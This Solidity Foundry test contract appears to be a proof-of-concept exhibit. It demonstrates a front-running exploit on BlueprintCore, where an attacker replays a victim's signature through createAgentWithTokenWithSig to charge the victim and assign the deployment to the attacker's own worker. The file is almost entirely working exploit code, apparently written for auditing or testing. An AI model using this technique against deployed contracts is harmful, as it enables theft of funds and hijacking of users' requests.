// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../src/BlueprintCore.sol";

contract Exploit_225_L02_r1 is ExhibitHarness {
    address internal victim;
    address internal attacker;
    address internal attackerWorker;
    address internal honestWorker;
    bytes32 internal victimProject;
    bytes32 internal probeProject;
    string internal proposal = "proposal";
    string internal serverURL = "https://example.com";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        victim = vm.addr(0xA11CE);
        attacker = address(0xBAD);
        attackerWorker = address(0xB0B);
        honestWorker = address(0xC0C);
        victimProject = keccak256("victim-project");
        probeProject = keccak256("probe-project");

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setup();
        _beforeProbe();
        bytes32 reqID = _attack();
        _assertAttack(reqID);
        _afterProbe(reqID);
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _beforeProbe() private {
        vm.prank(victim);
        bytes32 probeReq = blueprint.createProjectIDAndDeploymentRequest(probeProject, proposal, serverURL);
        vm.prank(honestWorker);
        bool okBefore = _probe(
            "honestWorkerPickup",
            address(blueprint),
            abi.encodeWithSelector(BlueprintCore.submitDeploymentRequest.selector, probeProject, probeReq)
        );
        assertTrue(okBefore, "honest worker pickup before attack failed");
    }

    function _attack() private returns (bytes32 reqID) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(victimProject, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(attacker);
        reqID = blueprint.createAgentWithTokenWithSig(
            victimProject, proposal, attackerWorker, serverURL, address(mockToken), sig
        );
    }

    function _assertAttack(bytes32 reqID) private {
        (BlueprintCore.Status status, address deployWorker) = blueprint.requestDeploymentStatus(reqID);
        assertEq(uint256(status), uint256(BlueprintCore.Status.Pickup), "request not picked by attacker worker");
        assertEq(deployWorker, attackerWorker, "attacker worker not assigned");
        assertEq(mockToken.balanceOf(victim), 900e18, "victim did not pay cost");
    }

    function _afterProbe(bytes32 reqID) private {
        vm.prank(honestWorker);
        bool okAfter = _probe(
            "honestWorkerPickup",
            address(blueprint),
            abi.encodeWithSelector(BlueprintCore.submitDeploymentRequest.selector, victimProject, reqID)
        );
        assertFalse(okAfter, "honest worker could still pick attacked request");
    }
}
